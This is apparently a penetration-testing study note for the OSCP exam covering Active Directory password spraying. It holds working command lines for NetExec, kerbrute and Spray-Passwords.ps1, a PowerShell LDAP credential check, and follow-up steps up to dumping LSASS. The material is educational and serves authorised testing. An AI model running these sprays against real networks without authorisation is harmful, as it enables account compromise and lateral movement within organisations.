# Password Spraying

## When

You have a list of valid domain users and want to find one weak password. Spraying tries **one password against many users**, never many passwords against one user.

## Goal

Get a valid credential without locking accounts, then check where it is local admin.

## Before you start

```shell
nxc smb <dc> -u <user> -p '<pass>' -d <domain> --pass-pol
```

> Gives the lockout threshold and the observation window. A threshold of 3 means at most 2 attempts per window, across **all** users.

```powershell
net accounts /domain
```

> Same data from a host, without credentials on the DC.

> **Never spray more attempts than the threshold allows.** Locking accounts is a destructive change and can cost the exam.

## Attacks

### 1. SMB spray (NetExec)

```shell
nxc smb <dc> -u users.txt -p '<password>' -d <domain> --continue-on-success
```

> `--continue-on-success` keeps going after the first hit: without it NetExec stops at the first valid credential and you miss the others.

```shell
nxc smb <range> -u users.txt -p '<password>' -d <domain> --continue-on-success
```

> Spray the whole range, not only the DC: the same password may work on a member server.

> `(Pwn3d!)` in the output means the account is **local admin** on that host.

### 2. Kerberos spray (kerbrute)

```shell
kerbrute passwordspray -d <domain> --dc <dc-ip> users.txt '<password>'
```

> Uses Kerberos instead of SMB: quieter, and it works when SMB is filtered. See [[OSCP/TTP/🗄️ Active Directory/Enumeration/Tools/kerbrute|kerbrute]].

```shell
kerbrute passwordspray -d <domain> --dc <dc-ip> users.txt '<password>' --safe
```

> `--safe` stops before locking accounts. Worth using on the exam.

### 3. LDAP bind (manual check)

```powershell
$domainObj = [System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()
$PDC = ($domainObj.PdcRoleOwner).Name
$SearchString = "LDAP://$PDC/"
$DistinguishedName = "DC=$($domainObj.Name.Replace('.', ',DC='))"
$SearchString += $DistinguishedName
New-Object System.DirectoryServices.DirectoryEntry($SearchString, "<user>", "<pass>")
```

> A single manual bind, to confirm one credential. If it returns an object, the credential is valid. Not a spraying tool.

### 4. From the host (Spray-Passwords.ps1)

```powershell
.\Spray-Passwords.ps1 -Pass '<password>'
.\Spray-Passwords.ps1 -File users.txt -Pass '<password>'
.\Spray-Passwords.ps1 -Pass '<password>' -Admin
```

> `-Admin` also tests administrator accounts. Use it only when the lockout policy allows it.

## After a hit

```shell
nxc smb <range> -u <user> -p '<password>' -d <domain>
nxc winrm <range> -u <user> -p '<password>' -d <domain>
```

> Re-run both against the whole range with the new credential. This is the strongest multiplier in the exam: one hit often opens three hosts you already scanned.

> Add the credential to the credential table in [[OSCP/TTP/🗄️ Active Directory/Playbook|Assumed Breach]] and re-spray with it.

## Common mistakes

```text
Many passwords against one user     → lockout, and it is not spraying
Ignoring --pass-pol                 → locked accounts
Stopping at the first hit           → missing other valid accounts
Spraying only the DC                → missing member servers
Not re-spraying after a new cred    → wasted time
```

## Dangerous Settings

```text
No lockout policy                  # unlimited attempts
Weak password policy               # seasonal passwords work
Same local admin password          # one hit opens many hosts
Password reuse across services     # SMB hit works on WinRM too
```

## Next

| Finding | Go to |
| --- | --- |
| Valid credential | `nxc smb <range>` to find where it is admin |
| `Pwn3d!` on a host | dump LSASS, then move again |
| Need usernames | [[OSCP/TTP/🗄️ Active Directory/Enumeration/Index\|Enumeration]] |
| Kerberos-only environment | [[OSCP/TTP/🗄️ Active Directory/Enumeration/Tools/kerbrute\|kerbrute]] |

## Related

- [[OSCP/TTP/🗄️ Active Directory/Enumeration/Tools/kerbrute|kerbrute]]
- [[OSCP/TTP/🗄️ Active Directory/Credential Access/LSASS|LSASS]]
- [[OSCP/TTP/🧩 Pre-exploitation/Password Attacks/Index|Index]]
- [[OSCP/TTP/🗄️ Active Directory/Playbook|Assumed Breach]]
